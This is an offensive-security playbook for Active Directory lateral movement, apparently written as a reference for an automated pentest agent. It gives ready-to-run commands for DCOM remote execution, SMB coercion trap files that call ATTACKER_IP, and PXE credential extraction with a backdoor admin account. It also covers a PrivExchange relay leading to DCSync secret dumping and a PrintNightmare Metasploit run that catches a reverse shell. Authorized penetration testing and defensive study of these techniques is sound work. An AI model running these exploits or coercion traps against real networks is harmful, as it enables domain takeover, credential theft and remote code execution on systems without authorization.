# AD Lateral Movement — DCOM, SMB Shares, PXE, Exchange & Print Spooler

## DCOM lateral movement

DCOM lets an authenticated user instantiate COM objects on a remote host; several built-in
application objects amount to remote command execution for a user with DCOM launch/activation
rights on the target.

**MMC20.Application** — `Document.ActiveView.ExecuteShellCommand`:
```powershell
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application","$TARGET"))
$com.Document.ActiveView.ExecuteShellCommand("C:\Windows\System32\calc.exe",$null,$null,7)
```

**ShellBrowserWindow** (Windows 10 only, absent on 7) and **ShellWindows**
via `ShellExecute`:
```powershell
$com = [Type]::GetTypeFromCLSID('C08AFD90-F2A1-11D1-8455-00A0C91F3880',"$TARGET")
$obj = [System.Activator]::CreateInstance($com)
$obj.Application.ShellExecute("cmd.exe","/c calc.exe","C:\windows\system32",$null,0)
```

**Office DCOM objects** — Excel `DDEInitiate`/`RegisterXLL`, Outlook
`CreateObject → Shell.Application → ShellExecute`, Visio `InvisibleApp`
`Addons`/`ExecuteLine`, Word `RunAutoMacro`:
```powershell
$excel = [activator]::CreateInstance([type]::GetTypeFromProgID("Excel.Application", "$TARGET"))
$excel.DisplayAlerts = $false
$excel.DDEInitiate("cmd", "/c calc.exe")
```

**Tooling** — Impacket's `dcomexec.py` drives MMC20/ShellWindows/
ShellBrowserWindow non-interactively; `CheeseTools`/`Invoke-DCOM.ps1` wrap
the broader method set (ExcelDDE, VisioAddonEx, OutlookShellEx, ExcelXLL,
VisioExecLine, OfficeMacro):
```bash
dcomexec.py -object MMC20 -silentcommand $DOMAIN/$USER:$PASSWORD@$TARGET 'whoami'
```
```powershell
Invoke-DCOM -ComputerName $TARGET -Method MMC20.Application -Command "calc.exe"
```
Non-admin users can sometimes execute DCOM objects too (`ExecuteDCOM`
BloodHound edge) depending on per-object AppID launch permissions — worth
checking even without local admin.

## SMB share abuse

**Read permission** — unauthenticated/guest/low-priv shares are frequently
readable; spider them for credentials, configs, and secrets:
```bash
nxc smb $TARGET -u guest -p '' -M spider_plus
smbmap -H $TARGET -r PATH
smbclient -I $TARGET -L ACTIVE -N -U ""
snaffler.exe -s -d domain.local -c $DC        # crawl every reachable computer's shares
```

**Write permission** — drop a shortcut file with a remote icon; anyone whose Explorer renders the
folder authenticates to fetch it over SMB:
```
# .scf
[Shell]
Command=2
IconFile=\\ATTACKER_IP\Share\test.ico
[Taskbar]
Command=ToggleDesktop
```
```
# .url
[InternetShortcut]
URL=whatever
WorkingDirectory=whatever
IconFile=\\ATTACKER_IP\%USERNAME%.icon
IconIndex=1
```
`.library-ms` and `.searchConnector-ms` XML files achieve the same via a
`simpleLocation`/`url` pointing at a WebDAV path (`\\<ATTACKER_NAME>@<HTTP_PORT>\folder` for a pod
receiver) — useful when SMB is filtered but WebDAV/WebClient is reachable.
`Farmer.exe`/`Crop.exe` automate generating and listening for these traps — Farmer listens on the
workstation it runs on (a target-side listener, `references/relay-lateral-movement.md` § Listener Ports):
```bash
farmer.exe 8888 0 c:\windows\temp\test.tmp
crop.exe \\fileserver\common mdsec.url \\workstation@8888\mdsec.ico
```
Have the receiver up before dropping the trap: an SMB icon path dials 445 — book 445 where the
victim reaches the pod directly, else `<SMB_RECEIVER>` or `smbserver.py` behind a pivot (forms in
`references/relay-lateral-movement.md` § Listener Ports) — a WebDAV path the booked
`<HTTP_RECEIVER>`; Responder (`--interface eth0 -v`, `--lm` for the LM downgrade) is operator setup
(`references/relay-lateral-movement.md` § Listener Ports).

## PXE boot image attacks

Weaknesses in the PXE boot process itself (MDT/SCCM deployment servers), before any credentials:

- **[F8]** during PXE boot spawns an administrator console on the deployed
  machine.
- **[SHIFT+F10]** during the initial Windows setup phase brings up a system
  console with SYSTEM-equivalent access — add a local admin or dump SAM/
  SYSTEM registry hives directly:
  ```powershell
  net user hacker Password123! /add
  net localgroup administrators hacker /add
  ```
- **PowerPXE** extracts the pre-boot WIM image over the wire and digs
  through it for embedded default credentials (deployment share service
  accounts are commonly baked into `Bootstrap.ini`):
  ```powershell
  Import-Module .\PowerPXE.ps1
  Get-PXEcreds -InterfaceAlias Ethernet
  # -> DHCP lease, BCD file path, TFTP download of the .wim, parsed Bootstrap.ini:
  # DeployRoot = \\LAB-MDT\DeploymentShare$
  # UserID = MdtService
  # UserPassword = Somepass1
  ```
- **The Lite Touch image by name**: WDS serves it over TFTP without the PXE exchange, and `wtftp` plays the PXE
  client from Linux (`skill_ref('sccm-methodology', 'mdt')` § Boot Image over TFTP).

Extracted credentials (an MDT/SCCM deployment-share account) are often over-privileged domain
accounts → `references/credential-access.md` / `references/recon.md` follow-up.

## Exchange-based coercion (PrivExchange-class)

**PrivExchange**: coerce the Exchange server (holding `WriteDacl` on the domain via
"Exchange Windows Permissions") into an HTTP auth you relay to LDAP to elevate your account —
fixed by the February 2019 Exchange updates.

The vector is EWS `PushSubscription` — any mailbox-holding domain user can make the Exchange server
authenticate over HTTP (not SMB) to an address of their choosing; HTTP-origin auth is what makes
the relay to LDAP effective (same signing/MIC dynamics as the WebClient booster).

```bash
# Confirm the Exchange server's identity (usually a member of "Exchange Servers"); pth-net's password slot also takes LMHASH:NTHASH
LD_LIBRARY_PATH=/opt/tools/pth-toolkit/lib/:/opt/tools/pth-toolkit/lib/private/ /opt/tools/pth-toolkit/bin/net \
  rpc group members "Exchange Servers" -I $DC_IP -U "$DOMAIN/$USER%$PASSWORD"

# Relay listener — escalate the relayed Exchange server auth (the callback is HTTP: a booked port)
ntlmrelayx.py -t ldap://$DC_HOST --escalate-user $CONTROLLED_USER <HTTP_RECEIVER>

# Trigger the PushSubscription coercion, pointing the callback at ntlmrelayx (-ap defaults to 80)
/opt/tools/PrivExchange/venv/bin/python3 /opt/tools/PrivExchange/privexchange.py -ah $ATTACKER_IP -ap <HTTP_PORT> \
  -u $EXCHANGE_USER -p $EXCHANGE_PASSWORD -d $DOMAIN $EXCHANGE_HOST
```
With no credentials at all, an unauthenticated relay can still reach the API via a patched
`httpattack.py` in ntlmrelayx's attack modules (modified Impacket is operator-provisioned, never an
edit of the installed one). Once the relayed escalation lands, the controlled account can DCSync:
```bash
secretsdump.py $DOMAIN/$CONTROLLED_USER@$DC_HOST -just-dc
```
`Exchange2domain.py` (not in the image: operator-provisioned) wraps the whole coercion→relay→DCSync
chain into one invocation. ntlmrelayx writes `aclpwn-<YYYYMMDD-HHMMSS>.restore` in its working
directory for each ACL it changes (the account's SID, the domain's DN): revert with
`dacledit.py -action remove -rights DCSync -principal <account> -target-dn '<domain DN>' -dc-ip $DC_IP '<domain>/<admin>:<password>'`
as part of cleanup, and `record_cleanup` the change until then.

## Exchange — modern attack surface & permission validation

The surface is version- and
permission-driven — fingerprint first, never assume:

1. **Version/build** — `Get-ExchangeServer | Select Name,AdminDisplayVersion` on a foothold;
   externally, OWA/ECP pages and headers leak build info. Map build → CU/SU with Microsoft's
   *Exchange Server build numbers and release dates*, then hand
   the exact build to the `cve` helper.
2. **Post-auth web surface** — the ProxyLogon/ProxyShell class places webshells through ECP/OWA;
   check IIS lockdown and the current SU before assuming reachability.
3. **Permission validation** (what a mailbox or service account can actually do):
   ```powershell
   Get-ManagementRoleAssignment | Where-Object {$_.Role -eq 'ApplicationImpersonation'}
   Get-MailboxPermission / Get-Mailbox -ResultSize Unlimited | …   # FullAccess / SendAs delegates
   Get-RoleGroupMember 'Organization Management'; Get-ADGroupMember 'Exchange Trusted Subsystem','Exchange Windows Permissions'
   ```
   `ApplicationImpersonation` (grantable via `New-ManagementRoleAssignment`)
   lets the holder act as any mailbox
   over EWS; "Exchange Trusted Subsystem"/"Exchange Windows Permissions" membership
   is the Exchange-server-to-DA path (fixed in 2019 defaults — check anyway).
4. **Mitigation checks to record**: current CU/SU installed (item 1 above),
   ECP disabled where unused, Extended Protection per virtual directory (below), NTLM restricted on
   Exchange vdirs, MFA on OWA/ECP.

**Relay into Exchange: Extended Protection is per virtual directory.** **Assumption:** a
recent server cannot be relayed to. Exchange 2019 has enabled Extended Protection by default since
CU14 (February 2024), but the recommended level differs by directory: front-end EWS, ActiveSync and
OAB only accept the token (a coerced Windows client sends one and is refused; NTLMv1 and clients
that send none get in), AutoDiscover and front-end PowerShell are off, front-end EWS is left off
for servers published through the Hybrid Agent, and it is not supported behind TLS offloading, so
such servers run without it. **Test:** read each directory's authentication
settings on a foothold, or probe it with `relayinformer`'s HTTP checks and a domain account.
**Proof:** a relayed login answered by that directory. **Not it:** an NTLM challenge, or an old
build number, says nothing of the level in force.

## Print Spooler coercion (PrintNightmare-class)

Beyond coercion (MS-RPRN, `references/relay-lateral-movement.md` § Coercion primitives), the Print Spooler's remote driver-installation RPC calls
(`RpcAddPrinterDriverEx`/`RpcAddPrinterDriver`) accept a client-supplied `DRIVER_INFO_2` pointing
at an attacker-hosted DLL and load it in the spooler's SYSTEM context — the **PrintNightmare**
pattern (CVE-2021-1675 / CVE-2021-34527), full RCE. Needs the Spooler enabled; on unpatched hosts
no further constraints, some variants additionally need permissive Point-and-Print keys. Modern
estates usually disable Spooler on DCs — verify reachability first.

**Bounded check before any exploit attempt**: confirm (a) the Spooler is running on
the target (`rpcdump.py`/`nxc smb … -M spooler`, `references/relay-lateral-movement.md` § Coercion primitives), (b) the patch level against
the July 6, 2021 OOB update for CVE-2021-34527 and the
Point-and-Print restrictions (`RestrictDriverInstallationToAdministrators`,
`HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Printers\PointAndPrint`), and (c) scope
sign-off — the RCE path below is crash-prone and a `destructive`/exploitative gate.
A vulnerable surface with no go-ahead is a *finding* (version + missing KB), not a run.

**Detect** whether the vulnerable RPC surface is exposed:
```bash
rpcdump.py @$TARGET_IP | egrep 'MS-RPRN|MS-PAR'
```

**Trigger the driver install** to get code execution as SYSTEM on the target. The Metasploit
module builds the DLL, serves it over SMB and catches the shell: run it in a `session`
(exec form: `skill_ref('internal-methodology', 'exec-safe-tools')`).
```bash
# $LISTENER_PORT: a port the harness allocated to you (assignment, or listener_request(purpose): shell / http / c2) — never a tool default
# The target dials SRVHOST on 445: book 445 where it reaches the pod directly. Behind a pivot, SRVHOST is the pivot's
# address, with `set ListenerBindAddress 127.0.0.1; set ListenerBindPort <BOOKED_SMB_PORT>` and the pivot's 445 forwarded
# to that port (references/relay-lateral-movement.md § Listener Ports)
msfconsole -q -x "use exploit/windows/dcerpc/cve_2021_1675_printnightmare; set RHOSTS $TARGET_IP; set SMBDomain $DOMAIN; set SMBUser $USER; set SMBPass $PASSWORD; set SRVHOST $ATTACKER_IP; set PAYLOAD windows/x64/shell_reverse_tcp; set LHOST $LOCAL_IP; set LPORT $LISTENER_PORT; run"
```
```powershell
# Windows-side, LPE-only variant when remote connections are rejected
Invoke-Nightmare -DriverName "Dementor" -NewUser "d3m3nt0r" -NewPassword "AzkabanUnleashed123*"
```
Codes worth recognizing: at the module's check `ERROR_ACCESS_DENIED` (`0x5`) means
patched, `ERROR_BAD_NET_NAME` or `ERROR_PATH_NOT_FOUND` vulnerable; `0x525`
(`ERROR_NO_SUCH_USER`) means the supplied account doesn't exist.

## Next steps

- NTLM relay to an ADCS HTTP enrollment endpoint (ESC8) → `skill_ref('adcs-methodology', 'adcs-relay-forgery')`
- Relaying Kerberos-adjacent material: AP-REQ relay → `references/kerberos-relay-pac.md`; delegation abuse → `references/kerberos-delegation.md`
- Captured/cracked hashes → `references/credential-access.md` (PtH, cracking), `references/credential-access-ntds.md` (DCSync)
- Machine accounts / RBCD grants created during a relay, kept as persistence → `references/persistence-misc.md` § krbtgt Delegation Abuse
- Primitives extending across a forest boundary → `references/trusts.md`
- SCCM/MDT beyond the PXE/WIM angle → `skill_ref('sccm-methodology', 'sccm-overview')`
- Running commands with working creds (psexec/wmiexec/evil-winrm, MSSQL exec/trusted-links) → `skill_ref('internal-methodology', 'file-services')` (SMB) / `skill_ref('internal-methodology', 'remote-access')` (WinRM) / `skill_ref('internal-methodology', 'databases-mssql')` (MSSQL); tunneling to unroutable hosts → `skill_ref('internal-methodology', 'pivot-ligolo-chisel')`
